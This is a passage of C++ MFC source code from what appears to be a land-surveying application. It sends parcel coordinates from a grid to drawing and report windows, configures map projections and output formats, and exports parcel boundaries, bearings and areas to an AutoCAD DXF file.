		BOOL f2 = s3.IsEmpty() || (s3.CompareNoCase(_T("Easting"))== 0);// easting
		BOOL RowIsEmpty =  f0 | f1 | f2;
		if(RowIsEmpty)
			continue;
		p3d[usedPoints].yy = s2d(s2);
		p3d[usedPoints].xx = s2d(s3);
		p3d[usedPoints].pointId = s1;
		usedPoints++;
		if(!table.GetTextMatrix(row + 1, 2).IsEmpty() && newPlotPoints>0)
		{
//		CString s1 = table.GetTextMatrix(newPlotStart, 1); s1.Trim();// point id
//		CString s2 = table.GetTextMatrix(newPlotStart, 3); s2.Trim();// northing
//		CString s3 = table.GetTextMatrix(newPlotStart, 4); s3.Trim();// easting
		p3d[usedPoints].yy = 0.0;
		p3d[usedPoints].xx = 0.0;
		p3d[usedPoints].pointId = "End";
		usedPoints++;
		newPlotStart = row+1;
		newPlotPoints = 0;
			continue;
		}
		newPlotPoints++;
	}
		EData* dd = new EData();
		dd->flags.sInt = usedPoints;
		dd->DInteger.high = (int)dest;
		dd->DInteger.low = 1;//always line (PlotType);
		COPYDATASTRUCT cds;
		cds.cbData = usedPoints * sizeof(CPoint3d);
		cds.dwData = (ULONG)dd;
		cds.lpData = p3d;
		LPARAM lParam = (LONG)&cds;
		WPARAM wParam = (LONG)hDrawing;
/*
		if((int)hDrawing == -1)
		{
			AfxMessageBox(IDS_NODRAWING_YET);
			delete[] p3d;
			delete dd;
		}
		else*/
			pWnd->FromHandle(hDrawing)->SendMessage(WM_COPYDATA, wParam, lParam);
	
		delete[] p3d;
		delete dd;
}
extern "C" void SendToDrawingO(CMSFlexGrid& table, HWND hDrawing, CWnd* pWnd, int PlotType, int dStart, bool dest)
{// send parcel record to drawing
	
	CWordArray rows;
	bool bPoints = SelectedRows(table, &rows) > 0; // rows will either be selected or not
	int nPoints = bPoints? rows.GetSize() : table.GetRows();
	int ds = bPoints? 0: dStart;
	int usedPoints = 0;
	CPoint3d* p3d = new CPoint3d[nPoints];
	CString str;
	int newPlotStart = 1, newPlotPoints = 0;// No of points in a parcel
	for(int i = ds; i < nPoints; i++)
	{
		long row = bPoints? rows[i]: i;
		CString s1 = table.GetTextMatrix(row, 1); s1.Trim();// point id
		CString s2 = table.GetTextMatrix(row, 3); s2.Trim();// northing
		CString s3 = table.GetTextMatrix(row, 4); s3.Trim();// easting
		BOOL f0 =  s1.IsEmpty() || (s1.CompareNoCase(_T("Pillar No."))== 0);// point id
		BOOL f1 = s2.IsEmpty() || (s2.CompareNoCase(_T("Northing"))== 0);// northing
		BOOL f2 = s3.IsEmpty() || (s3.CompareNoCase(_T("Easting"))== 0);// easting
		BOOL RowIsEmpty =  f0 | f1 | f2;
		if(RowIsEmpty)
			continue;
		p3d[usedPoints].yy = s2d(s2);
		p3d[usedPoints].xx = s2d(s3);
		p3d[usedPoints].pointId = s1;
		usedPoints++;
		if(!table.GetTextMatrix(row + 1, 2).IsEmpty() && newPlotPoints>0)
		{
		CString s1 = table.GetTextMatrix(newPlotStart, 1); s1.Trim();// point id
		CString s2 = table.GetTextMatrix(newPlotStart, 3); s2.Trim();// northing
		CString s3 = table.GetTextMatrix(newPlotStart, 4); s3.Trim();// easting
		p3d[usedPoints].yy = s2d(s2);
		p3d[usedPoints].xx = s2d(s3);
		p3d[usedPoints].pointId = s1;
		usedPoints++;
		newPlotStart = row+1;
		newPlotPoints = 0;
			continue;
		}
		newPlotPoints++;
	}
	// Note Dest = 1 for map output
	//           = 0 for .csv output
		EData* dd = new EData();
		dd->flags.sInt = usedPoints;
		dd->DInteger.high = (int)dest;
		dd->DInteger.low = 2;//always polygon (PlotType);
		COPYDATASTRUCT cds;
		cds.cbData = usedPoints * sizeof(CPoint3d);
		cds.dwData = (ULONG)dd;
		cds.lpData = p3d;
		LPARAM lParam = (LONG)&cds;
		WPARAM wParam = (LONG)hDrawing;
/*
		if((int)hDrawing == -1)
		{
			AfxMessageBox(IDS_NODRAWING_YET);
			delete[] p3d;
			delete dd;
		}
		else*/
			pWnd->FromHandle(hDrawing)->SendMessage(WM_COPYDATA, wParam, lParam);
	
		delete[] p3d;
		delete dd;
}
extern "C" void SendToDrawing(CMSFlexGrid& table, HWND hDrawing, CWnd* pWnd, int PlotType, int dStart, bool dest)
{// send parcellation to drawing
	
	CWordArray rows;
	bool bPoints = SelectedRows(table, &rows) > 0; // rows will either be selected or not
	int nPoints = bPoints? rows.GetSize() : table.GetRows();
	int ds = bPoints? 0: dStart;
	int usedPoints = 0;
	CPoint3d* p3d = new CPoint3d[nPoints];
	CString str;

	for(int i = ds; i < nPoints; i++)
	{
		long row = bPoints? rows[i]: i;
		CString s1 = table.GetTextMatrix(row, 0); s1.Trim();// point id
		CString s2 = table.GetTextMatrix(row, 3); s2.Trim();// northing
		CString s3 = table.GetTextMatrix(row, 4); s3.Trim();// easting
		CString s4 = table.GetTextMatrix(row, 6); s4.Trim();// info columns
		BOOL f0 = s1.IsEmpty() || (s1.CompareNoCase(_T("Point Id"))== 0);// point id
		BOOL f1 = s2.IsEmpty() || (s2.CompareNoCase(_T("Northing"))== 0);// northing
		BOOL f2 = s3.IsEmpty() || (s3.CompareNoCase(_T("Easting"))== 0);// easting
		BOOL RowIsEmpty =  f0 | f1 | f2;
		if(RowIsEmpty)
			continue;
		p3d[usedPoints].yy = s2d(s2);
		p3d[usedPoints].xx = s2d(s3);
		p3d[usedPoints].pointId = s1;
		if(s4.IsEmpty())
			p3d[usedPoints].extraData1 = _T("");
		else
			p3d[usedPoints].extraData1 = s4;
		usedPoints++;
	}
		EData* dd = new EData();
		dd->flags.sInt = usedPoints;
		dd->DInteger.high = (int)dest;
		dd->DInteger.low = 2;//always polygon (PlotType);
		COPYDATASTRUCT cds;
		cds.cbData = usedPoints * sizeof(CPoint3d);
		cds.dwData = (ULONG)dd;
		cds.lpData = p3d;
		LPARAM lParam = (LONG)&cds;
		WPARAM wParam = (LONG)hDrawing;
/*
		if((int)hDrawing == -1)
		{
			AfxMessageBox(IDS_NODRAWING_YET);
			delete[] p3d;
			delete dd;
		}
		else*/
			pWnd->FromHandle(hDrawing)->SendMessage(WM_COPYDATA, wParam, lParam);
	
		delete[] p3d;
		delete dd;
}
extern "C" void SendToDatabase(CMSFlexGrid& table, HWND hDatabase, CWnd* pWnd)
{
	CWordArray rows;
	int nPoints = rows.GetSize();
	CPoint3d* p3d = new CPoint3d[nPoints];

	for(int i = 0; i < nPoints; i++)
	{
		long row = rows[i];
		BOOL f0 = table.GetTextMatrix(row, 0L) != _T("");// point id
		BOOL f1 = table.GetTextMatrix(row, 3L) != _T("");// northing
		BOOL f2 = table.GetTextMatrix(row, 4L) != _T("");// easting
		BOOL RowIsEmpty =  (f0 && f1 && f2)? 0 : 1;
		if(!RowIsEmpty)
		{;
		}
		p3d[i].zz = s2d(table.GetTextMatrix(row, 5L));
		p3d[i].xx = s2d(table.GetTextMatrix(row, 4L));
		p3d[i].yy = s2d(table.GetTextMatrix(row, 3L));
		p3d[i].pointId = table.GetTextMatrix(row, 0L);
	}

		COPYDATASTRUCT cds;
		cds.cbData = nPoints * sizeof(CPoint3d);
		cds.dwData = nPoints;
		cds.lpData = p3d;
		LPARAM lParam = (LONG)&cds;
		WPARAM wParam = (LONG)pWnd;
		if((int)hDatabase == -1)
			AfxMessageBox(IDS_NODATABASE_YET);
		else
			pWnd->FromHandle(hDatabase)->SendMessage(WM_COPYDATA, 0, lParam);
	
		delete[] p3d;
}
extern "C"  void SendToReportStr(CString& Text, HWND hReport, CWnd* pWnd, int nFormat, BOOL bAppend)
{
	/* 
	send text to report
	dwData  Specifies data to be passed to the receiving application. 
	cbData  Specifies the size, in bytes, of the data pointed to by the lpData member. 
	lpData Pointer to data to be passed to the receiving application. This member can be NULL. 
	*/
	COPYDATASTRUCT cds;
	cds.dwData = 0;
	cds.cbData = Text.GetLength();
	cds.lpData = Text.GetBuffer();
	LPARAM lParam = (LONG)&cds;
	WPARAM wParam = (LONG)pWnd;
	if((int)hReport == -1)
		AfxMessageBox(IDS_NOREPORT_YET);
	else
		pWnd->FromHandle(hReport)->SendMessage(WM_COPYDATA, wParam, lParam);
	    //pWnd->FromHandle(hReport)->SendMessage(WM_USER_GETREPORT, wParam, lParam);

}
extern "C"  void SendToReport(CMSFlexGrid& table, CWordArray& rows, CWordArray& cols, HWND hReport, CWnd* pWnd, int nFormat, BOOL bAppend)
{// send table data to report
	int nCols, nRows = rows.GetSize();// no of rows
	int row, col;
	nCols = cols[0] == -1 ? table.GetCols() : cols.GetSize();
		if(nCols > table.GetCols())
			nCols = table.GetCols();

//	if(cols[0] == -1)
//		nCols = table.GetCols();// all columns
//	else
//	{
//		nCols = cols.GetSize();// selected columns
//		if(nCols > table.GetCols())
//			nCols = table.GetCols();
//	}
	CString separator(_T("\t, "));// separator can be tab, coma, space
	CString s;

	for(int i = 0; i < nRows; i++)
	{
		row = rows[i];

		for(int c = 0; c < nCols; c++)
		{
			col = cols[c];
			s.Append(table.GetTextMatrix(row, col));
			s += separator[nFormat];
		//	s.Append(separator[nFormat]);//add separator after each column
		}
		s.Append(_T("\r"));// add carriage return at end of row
	}
	s.Append(_T("\n"));// add new line at end

	COPYDATASTRUCT cds;
	cds.cbData = s.GetLength();
	cds.dwData = nRows;
	cds.lpData = s.GetBuffer();
	LPARAM lParam = (LONG)&cds;
	WPARAM wParam = (BOOL)bAppend;
	if((int)hReport == -1)
		AfxMessageBox(IDS_NOREPORT_YET);
	else
		pWnd->FromHandle(hReport)->SendMessage(WM_COPYDATA, wParam, lParam);
	    //pWnd->FromHandle(hReport)->SendMessage(WM_USER_GETREPORT, wParam, lParam);
}
extern "C"  void ClickOn(CMSFlexGrid& table, int index, CComboBox& cb, HWND hWnd)
{
	CRect rectCntrl;
	DisplayRect(table, rectCntrl, hWnd);
	CString mPrevText;
	int iCol = table.GetColSel();
	CString str;

	cb.ShowWindow(SW_NORMAL);
	cb.ResetContent();
	cb.MoveWindow(rectCntrl.left, rectCntrl.top, rectCntrl.right, rectCntrl.bottom);
	cb.SetFocus();
	cb.SetCurSel(index);
}
extern "C"  void DisplayRect(CMSFlexGrid& table, CRect &rectData, HWND hWnd)
{
	CRect rectWnd;
	table.GetWindowRect(&rectWnd);
	LPPOINT lpt = new CPoint();
	lpt->x = rectWnd.left + (table.GetCellLeft()/15);
	lpt->y = rectWnd.top + (table.GetCellTop()/15); 
	ScreenToClient(hWnd, lpt);
	rectData.left =lpt->x;
	rectData.top = lpt->y; 
	lpt->x = table.GetCellWidth()/15; 
	lpt->y = table.GetCellHeight()/15; 
	ScreenToClient(hWnd, lpt);
	rectData.right = lpt->x; 
	rectData.bottom = lpt->y; 
}

extern "C"  void KillFocus(CMSFlexGrid& table, CComboBox& cb)
{
	CString strCombo;
	int iRow, iCol;

	iRow = table.GetRowSel();
	iCol = table.GetColSel();

	cb.GetWindowText( strCombo);
	table.SetTextMatrix( iRow, iCol, strCombo);
	cb.ShowWindow(SW_HIDE);
}
extern "C"  int SelectedRows(CMSFlexGrid& table, CWordArray* rows)
{
	rows->SetSize(0);
	table.SetRedraw(false);
	table.SetCol(0);
	for(long row = 0; row < table.GetRows(); row++)
	{
		table.SetRow(row);
		if(table.GetCellBackColor() == table.GetBackColorSel())
			rows->Add(row);
	}
	table.SetRedraw(true);
	return rows->GetCount();
}

extern "C" void InsertOneItem(CListCtrl* listObj, CStringArray& strArray)
{
	int Nelem = strArray.GetSize();
	LVITEM lvitem;

	for(int i = 0; i < Nelem; i++)
	{
		lvitem.mask = LVIF_TEXT;
		lvitem.iItem = 0;
		lvitem.iSubItem = i;
		lvitem.pszText = strArray[i].GetBuffer();
		if(!i)
			listObj->InsertItem(&lvitem);
		else
            listObj->SetItem(&lvitem);
	}
	listObj->SetHotItem(0);
}
extern "C" void SetColumns(CListCtrl* listObj, CStringArray& strArray)
{
	int Nelem = strArray.GetSize();
	
	LVCOLUMN lvcolumn;
	lvcolumn.mask = LVCF_FMT | LVCF_SUBITEM | LVCF_TEXT | LVCF_WIDTH;
	lvcolumn.fmt = LVCFMT_LEFT;
	lvcolumn.cx = 100;

	DWORD dwStyle = listObj->SendMessage(LVM_GETEXTENDEDLISTVIEWSTYLE, 0, 0);
	dwStyle |= LVS_EX_FULLROWSELECT | LVS_EX_GRIDLINES | LVS_EX_TRACKSELECT
		| LVS_EX_HEADERDRAGDROP | LVS_EX_ONECLICKACTIVATE;
	listObj->SendMessage(LVM_SETEXTENDEDLISTVIEWSTYLE, 0, dwStyle);

	for(int i = 0; i < Nelem; i++)
	{
		lvcolumn.pszText = strArray[i].GetBuffer();
		lvcolumn.iSubItem = i;
		lvcolumn.cchTextMax = strArray[i].GetLength();
		listObj->InsertColumn(i,&lvcolumn);
	}

}

extern "C" long AddRow(CMSFlexGrid &table, long r)
{
	long rs;
	table.SetRows((rs = table.GetRows() + r));
	return rs - 1;
}
extern "C" long AddColumn(CMSFlexGrid &table, long r)
{
	long cs;
	table.SetCols((cs = table.GetCols() + r));
	return cs - 1;
}
extern "C" void AddRowNumber(CMSFlexGrid& grid, long col)
{
	// numbers will be appended to comment column or last column or col (!= -1)
	long rcol = col;
	CString sq, s;
	if(col == -1)
	{
		s.LoadString(IDS_COMMENT);
		s.MakeUpper();
		rcol = 0;
		while((sq = grid.GetTextMatrix(0L, rcol)).Find(s) != -1)
			if(rcol < grid.GetCols() - 1)
					rcol++;
	}
	for(long r = 1; r < grid.GetRows(); r++)
	{
		s.Format(_T("< %d >"), r);
		s.Append(grid.GetTextMatrix(r, rcol));
		grid.SetTextMatrix(r, rcol, s);
	}
}
extern "C" void RemoveRowNumber(CMSFlexGrid& grid, long col)
{	// numbers will be removed from comment column or last column
	CString sq, s;
	long rcol = col;
	int i;
	if(col == -1)
	{
		s.LoadString(IDS_COMMENT);
		s.MakeUpper();
		rcol = 0;
		while((sq = grid.GetTextMatrix(0L, rcol)).Find(s) != -1)
			if(rcol < grid.GetCols() - 1)
					rcol++;
	}
	for(long r = 1; r < grid.GetRows(); r++)
	{
		s = grid.GetTextMatrix(r, rcol);
		i = s.Find(_T(">")) + 1;
		grid.SetTextMatrix(r, rcol, s.Right(s.GetLength() - i));
	}

}
extern "C" void PredictStub(CString str1, CString str2, CString& stub)
{
	CString s0, s1, s2;
	if(str1.IsEmpty() || str2.IsEmpty())
		return ;// don't predict for empty string

	if(!stub.IsEmpty())
		return;// stub is not blank
	s2= str2;
	s1 = str1;
	s1.TrimLeft();
	s2.TrimLeft();
	stub.Empty();
	int length = __min(s1.GetLength(), s2.GetLength());
	if(length > 0)
	{
	s0.Empty();
	int d, i = 0;
	while( s2[i] == s1[i] )
	{
		if(isdigit(s2[i]) && s2.Find('.') == -1)
			break;
		s0 +=s2[i];
		if(++i == length)
			break;
	}// repeated up to here!
	stub = s0;
	if(stub.IsEmpty())
		return;

	if((d = s0.GetLength()) < length)
		{
		s0.Empty();
//		char buffer[20];
		for(i = d; i < length; i++)
			{
			if(!isdigit(s2[i]))
				break;
			s0+=s2[i];
			}
		if(s2.Find('.') != -1)
			{// it is a floating number ie digits althrough
			return;
			}
		else if(i == length)
			{// it is an integer or floating number ie digits althrough
				// advance number by 1
			s0 = i2s(s2i(s0) + 1);
			stub.Insert(d,s0);
			}
		else// contains suffix containing non-digits
			{
			s0 = i2s(s2i(s0) + 1);
			stub.Insert(d,s0);

			d = stub.GetLength();
			i = length - d;
			s0.Empty();
			for(i = i; i < length; i++)
				s0+=s2[i];
			stub.Insert(d, s0);
			}
		}
	return;
	}
	return;
}
extern "C" void GotoRowNumber(CMSFlexGrid& grid, long row)
{
		grid.SetTopRow(row);
		grid.SetRow(row);
		grid.SetCol(0L);
		grid.SetColSel(0L);
		grid.SetRowSel(row);

}
extern "C" void SetProjectiongrid() 
{
	CString str;
	str.Format(IDS_GRID);
	CPropertySheet pg(str);
	
	CLtmgrids ltm;
	CNtmgrid ntm;
	CUtmzoning utm;

	pg.AddPage(&ltm);
	pg.AddPage(&utm);
	pg.AddPage(&ntm);

	ltm.SetSF(CRegData::LtmScaleFactor);
	ltm.SetFE(CRegData::LtmFalseEasting);
	ltm.SetFN(CRegData::LtmFalseNorthing);
	ltm.SetCM(CRegData::LtmCentralMeridian);
	ltm.SetGrid(CRegData::LtmName);

	utm.SetZone(CRegData::UtmZone);

	if (pg.DoModal () == IDOK)
	{
//local grid
		if(ltm.m_local)
		{
			CRegData::LtmScaleFactor = ltm.GetSF();
			CRegData::LtmFalseEasting = ltm.GetFE();
			CRegData::LtmFalseNorthing = ltm.GetFN();
			CRegData::LtmCentralMeridian = ltm.GetCM().radian;//cm.radian;
			CRegData::LtmName = ltm.GetGrid();
			}
		else			

		{
			CRegData::LtmScaleFactor = ntm.GetSF();
			CRegData::LtmFalseEasting = ntm.GetFE();
			CRegData::LtmFalseNorthing = ntm.GetFN();
			CRegData::LtmCentralMeridian = ntm.GetCM().radian;
			CRegData::LtmName = ntm.GetBelt();
		}
//utm
			CRegData::UtmScaleFactor = utm.GetSF();
			CRegData::UtmFalseEasting = utm.GetFE();
			CRegData::UtmFalseNorthing = utm.GetFN();
			CRegData::UtmCentralMeridian = utm.GetCM().radian;
			CRegData::UtmName = utm.GetZone();
			CRegData::UtmZone = utm.m_zone;
	}

	CRefEllipsoid refell;
	if(refell.DoModal() == IDOK)
	{
		CRegData::Ellipsoid = refell.GetName();
		CRegData::MajorAxis = refell.GetSemiMajorAxis();
		CRegData::Flattening = refell.GetFlattening();

	}
	

}
extern "C" void SetOutputFormats()
{
		
	CPropertySheet pg(_T("Set Output Formats"));
	CAngleFormats af;
	COutputSpecs os;

	pg.AddPage(&af);
	pg.AddPage(&os);
	if (pg.DoModal () == IDOK)
	{
		// format for latitude and longitude
		COutputSpecs::GEOFormat = af.m_angFormat;// angular, dms
		COutputSpecs::ANGFormat = af.m_angFormat;// angular, dms

		COutputSpecs::DSTFormat = os.m_distanceFormat;// distance format
		COutputSpecs::XYZFormat = os.m_coordinateFormat;//xyz format

	}
}
extern "C" int GetOutFormat(CString& dFormat, CString& aFormat)
{
	CString str = _T("Select Output Specifications");
//	str.Format(IDS_GRID);
	CPropertySheet pg(str);
	
	CAngleFormats af;
	COutputSpecs os;
	int AngleType;

	pg.AddPage(&af);
	pg.AddPage(&os);

	if (pg.DoModal () == IDOK)
	{
		AngleType = af.m_AngleType;

		if(af.m_dms)
			COutputSpecs::m_dmsFormat = af.m_angFormat;
		else if(af.m_dd)
			COutputSpecs::m_ddFormat = af.m_angFormat;
		else if(af.m_grad)
			COutputSpecs::m_gradFormat = af.m_angFormat;
		else if(af.m_radian)
			COutputSpecs::m_radianFormat = af.m_angFormat;
	//	COutputSpecs::m_distanceFormat = os.m_distanceFormat;// distance
	//	COutputSpecs::m_coordinateFormat = os.m_coordinateFormat;
}
	return AngleType;
}
extern "C" int GetPlotBound(CMSFlexGrid& grid, int& pStart, int& pEnd, LISTTYPES ListType) 
{

	if(ListType == parcelation)
	{ 
		pEnd = CPrintingColumns::RowsPerPage + pStart;
		if( grid.GetRows()-1 < pEnd)
		{
			pEnd = grid.GetRows() - 1;
		}
		else
		{
			while( grid.GetTextMatrix(pEnd, 0) != _T("Point Id") )
				pEnd--;
			pEnd--;// for each block to always end on free line
		}

	}
	return (pEnd - pStart + 1);
}
extern "C" bool TranformListTable(CMSFlexGrid& grid, int RowStart, int RowEnd, LISTTYPES trav, double nCor, double eCor)
{
	
	CString str;   
	long northingColsT, eastingColsT, heightColsT;

	int rs;

		// get headers
		str.Format(IDS_NORTHING_HEADER);
		northingColsT = GetHeaderCol(&grid, str, 0L);
		str.Format(IDS_EASTING_HEADER);
		eastingColsT = GetHeaderCol(&grid, str, 0L);
		str.Format(IDS_HEIGHT_HEADER);
		heightColsT = GetHeaderCol(&grid, str, 0L);

	double x1, y1, z1;
	CString fPoint, pointId;

	rs = RowStart;
	while (rs < RowEnd - 1)
	{

		while ((fPoint = grid.GetTextMatrix(rs, 0)).IsEmpty() || fPoint == _T("Point Id") )
				rs++;
		pointId = fPoint/* = grid.GetTextMatrix(rs, 0)*/;
		// copy Z, N, E
			str=grid.GetTextMatrix(rs, heightColsT);
			z1 = s2d(str);
			str=grid.GetTextMatrix(rs, northingColsT);
			y1 = s2d(str) + nCor;
			grid.SetTextMatrix(rs, northingColsT, d2s(y1));
			str=grid.GetTextMatrix(rs, eastingColsT);
			x1 = s2d(str) + eCor;
			grid.SetTextMatrix(rs, eastingColsT, d2s(x1));
			
	rs++;
	}// end whileloop
	return true;
}
extern "C" BOOL WriteACADDXF(CMSFlexGrid& grid, int RowStart, int RowEnd, ACADOBJ ObjType, LISTTYPES trav, bool lib)
{
	

//	DWORD dwFlags = OFN_HIDEREADONLY | OFN_OVERWRITEPROMPT | OFN_EXPLORER | OFN_CREATEPROMPT | OFN_NOCHANGEDIR;
	DWORD dwFlags = OFN_HIDEREADONLY | OFN_OVERWRITEPROMPT | OFN_EXPLORER | OFN_NOCHANGEDIR;

	CFileDialog  myFileDlg(TRUE, _T("dxf"), _T("DXFOutput.dxf"),dwFlags,_T("Data Exchange Format Files (*.dxf)|*.dxf|All Files (*.*)|*.*||"));
	myFileDlg.m_ofn.lpstrTitle = _T("Opening DXF File");

	myFileDlg.DoModal();
	CString myDXFFile = myFileDlg.GetPathName();


	CStringList PointhasBnPlotted;
	CStringList LinehasBnPlotted;
	CCreateDXF mydxf;
	CString str;

	double minX=0.0, minY=0.0, maxX=0.0, maxY=0.0;

        DL_Dxf* dxf = new DL_Dxf();
        DL_Codes::version exportVersion = DL_Codes::AC1015;
        DL_WriterA* dw = dxf->out((char*)myDXFFile.GetBuffer(), exportVersion);
        if (dw==NULL) 
            {
            printf("Cannot open file 'myfile.dxf' for writing.");
            return false;
            }
        mydxf.DxfBegin(dw, dxf);
// open a file
	// get file dialog to open the data file
	long northingColsT, eastingColsT, heightColsT, pointIDColsT;

	int rs, n = 0,ri = 1;

	if(trav == traversing)
	{
	pointIDColsT = 1;
	northingColsT = 11;
	eastingColsT = 12;
	str.Format(IDS_HEIGHT_HEADER);
	heightColsT = GetHeaderCol(&grid, str, 0L);
	ri = 3;
	}
	else
	{
	// get headers
	pointIDColsT = 0;
	str.Format(IDS_NORTHING_HEADER);
	northingColsT = GetHeaderCol(&grid, str, 0L);
	str.Format(IDS_EASTING_HEADER);
	eastingColsT = GetHeaderCol(&grid, str, 0L);
	str.Format(IDS_HEIGHT_HEADER);
	heightColsT = GetHeaderCol(&grid, str, 0L);
	}
	double x1, y1, z1, x2, y2, z2;
	double X, Y;
	float nPts;
	CString fPoint, pointId, distance;
	CString strArea, block, plot;
	CGeometry geom;
	CStringArray plotList, blockList, areaList;

	bool maxmin = true;

	rs = RowStart;
	while (rs < RowEnd - 1)
	{

		while ((fPoint = grid.GetTextMatrix(rs, 0)).IsEmpty() || fPoint == _T("Point Id") )
				rs++;
		pointId = fPoint/* = grid.GetTextMatrix(rs, 0)*/;pointId.Trim();
		X = 0.0; Y = 0.0; nPts = 0.0;
		long arearowstart = rs;
		do 
		{// copy Z, N, E
			str=grid.GetTextMatrix(rs, heightColsT);
			z1 = Str2Dbl(str);
			str=grid.GetTextMatrix(rs, northingColsT);
			y1 = Str2Dbl(str);
			str=grid.GetTextMatrix(rs, eastingColsT);
			x1 = Str2Dbl(str);
			if(maxmin)
			{
			minX = x1;
			minY = y1;
			maxX = x1;
			maxY = y1;
			maxmin = false;
			}
			else
			{
			minX = min(minX, x1);
			minY = min(minY, y1);
			maxX = max(maxX, x1);
			maxY = max(maxY, y1);
			}
			
			X+=x1;
			Y+=y1;
			nPts+=1.0;
//			if(ObjType == acad_point)
                 mydxf.Point(x1, y1, dw, dxf, 45);
//			else if(ObjType == line)
//			{
				CString thisline = pointId + grid.GetTextMatrix(rs+1, 0);thisline.Trim();
				CString thislineagain = (grid.GetTextMatrix(rs+1, 0)) .Trim() + pointId;
			//	thislineagain.Trim();

				str=grid.GetTextMatrix(rs+1, heightColsT);
				z2 = Str2Dbl(str);
				str=grid.GetTextMatrix(rs+1, northingColsT);
				y2 = Str2Dbl(str);
				str=grid.GetTextMatrix(rs+1, eastingColsT);
				x2 = Str2Dbl(str);


				CDms dms(geom.BearingFromXY(x1, y1, x2, y2));
				CDms rot(geom.AntiClockwiseAngleFromXY(x1, y1, x2, y2));
				distance.Format(_T("%12.3f"), geom.DistanceFromXY(x1, y1, x2, y2));
				double xx, yy, xd, yd, xsep, ysep;
				xd = x1 + (x2 - x1)/4.0;
				yd = y1 + (y2 - y1)/4.0;
				xx = x1 + (x2 - x1)/6.0;
				yy = y1 + (y2 - y1)/6.0;
				xsep = 2.5 * cos(dms.radian);
				ysep = 2.5 * sin(dms.radian);
                CString bds = dms.m_sResult + "\\P^I" + distance;
/*				POSITION pos;

				CString ls;
				for(int k=0; k < LinehasBnPlotted.GetCount(); k++)
				{
					pos = LinehasBnPlotted.FindIndex(k);
					ls += (CString)LinehasBnPlotted.GetAt(pos) + _T("\n");
				}
					AfxMessageBox(ls);
*/
				if ( LinehasBnPlotted.Find(thisline) == NULL && LinehasBnPlotted.Find(thislineagain) == NULL) // Hunt for thisline or thislineagain
				{
					mydxf.Line(x1, y1, x2, y2, dw, dxf, 45, layer_bline);
                    mydxf.MText(xd + xsep, yd + ysep, CCreateDXF::m_dbTextSize, rot.radian, (char*)bds.GetBuffer(), dw, dxf, 45, layer_vector);

                    LinehasBnPlotted.AddHead(thisline);
				}

				if(PointhasBnPlotted.Find(pointId) == NULL)
				{
					mydxf.Point(x1, y1, dw, dxf, 45, layer_PointMarker);
                    mydxf.Text(x1-1.0, y1-1.0, CCreateDXF::m_dbTextSize, rot.degrees+90.0, (char*)pointId.GetBuffer(), dw, dxf, 45, layer_vector);
                    PointhasBnPlotted.AddHead(pointId);
				}
//			}

			rs++; if(rs > RowEnd - 1)
				break;
		pointId = grid.GetTextMatrix(rs, 0L);
		}while (fPoint != pointId);// end doloop
		
		if(/*rs < RowEnd - 1 ||*/ CCreateDXF::m_ShowArea)
		{// for every plot write
			double area = geom.Area(&grid, arearowstart, rs, northingColsT, eastingColsT);
			plot =grid.GetTextMatrix(rs-3, 6L); plot.Trim();
			block=grid.GetTextMatrix(rs-4, 6L); block.Trim();

 			strArea = grid.GetTextMatrix(rs, 6L);
			strArea = strArea.Right(strArea.GetLength() - 6);strArea.Trim();
			mydxf.Text(X/nPts, Y/nPts-1, CCreateDXF::m_BlockPlotTextSize, 0, (char*)block.GetBuffer(), dw, dxf, 45, layer_plot_Ids);
			mydxf.Text(X/nPts, Y/nPts-3, CCreateDXF::m_BlockPlotTextSize, 0, (char*)plot.GetBuffer(), dw, dxf, 45, layer_plot_Ids);
 			mydxf.Text(X/nPts-3, Y/nPts-5, CCreateDXF::m_BlockPlotTextSize, 0, (char*)strArea.GetBuffer(), dw, dxf, 45, layer_area);

			plotList.Add(plot); blockList.Add(block); areaList.Add(strArea);
		}

	rs++;
	}// end whileloop
	//plot border round the plan
	//     minX-g, maxY+g               minX+g, maxY+g
	//      ____________________________
	//		|                          |
	//		|                          |
	//		|                          |
	//		|      map border          |
	//      |                          |
	//      |                          |
	//      |                          |
	//      |__________________________|
	//      minX-g, maxY-g             maxX+g, minY-g
			
	double roundingFactorX = CCreateDXF::m_Scale / CCreateDXF::m_GridIntervalX;
	double roundingFactorY = CCreateDXF::m_Scale / CCreateDXF::m_GridIntervalY;
	double oxw = maxX - minX;
	double oyw = maxY - minY;

//	minX = floor((minX/roundingFactorX)*roundingFactorX -roundingFactorX);// rounding off to grid interval
//	maxX = floor((maxX/roundingFactorX)*roundingFactorX +roundingFactorX);
 //   minX = minX-(maxX-minX)*0.5;
 //   maxX = maxX+(maxX-minX)*0.5;
 //   minY = minY-(maxY-minY)*0.5;
 //   maxY = maxY+(maxY-minY)*0.5;

	CPaperSize ps;
	double xw = (maxX - minX)*1000/CCreateDXF::m_Scale;
	double yw = (maxY - minY)*1000/CCreateDXF::m_Scale;
	CSize size(ps.GetPaperSize(xw, yw));//paper size gap in millimetre

	double gapx = size.cx * CCreateDXF::m_Scale/1000.0;// drawing unit
	double gapy = size.cy * CCreateDXF::m_Scale/1000.0;
    maxY = minY+2.5*gapy;
    minY = minY - 0.5*gapy;
    maxX = minX+1.5*gapx;///float(ps.m_StandardSize);
    minX = minX-gapx*0.5;///float(ps.m_StandardSize);// centre plotting along east-west

	int nSpacesX = (maxX - minX)/CCreateDXF::m_GridIntervalX + 0.5;
	int nSpacesY = (maxY - minY)/CCreateDXF::m_GridIntervalY + 0.5;
    maxY = minY + nSpacesY * CCreateDXF::m_GridIntervalY;
    maxX = minX + nSpacesX * CCreateDXF::m_GridIntervalX;

    float bG = CCreateDXF::m_BorderGap+ps.m_StandardSize;
	mydxf.DXFGridLines(minX, minY, maxX, maxY, dw, dxf, 180);
	mydxf.DXFBorder(minX-bG, minY-bG, maxX+bG, maxY+bG, dw, dxf, 44);
 	CString s =_T("Area Listing");
   if (plotList.GetCount() > 3)
    {
	double txpx = minX-bG;
	double txpy;
	int yf=0;
/*
	int i,j;
	CStringArray fblockList, fplotList, fareaList;
	for(i = 0; i < blockList.GetCount(); i++)
	{
		block = blockList[i];
		for(j = i; j < blockList.GetCount(); j++)
			if(block == blockList[j])
			{
				fplotList.Add(plotList[j]);
				fareaList.Add(areaList[j]);
			}
			fblockList.Add(block);
	}
	plotList.RemoveAll();plotList.SetSize(0);
	blockList.RemoveAll();blockList.SetSize(0);
	areaList.RemoveAll();areaList.SetSize(0);
	*/
	block = _T("none");
    mydxf.Text(minX-bG+1, maxY-8.0, CCreateDXF::m_AreaListingTextSize, 0.0, (char*)s.GetBuffer(), dw, dxf, 44, layer_areaListing);
        
    for(int i = 0; i < plotList.GetCount(); i++)
	{
		    txpy = maxY - 10.0 - float(yf * 2);
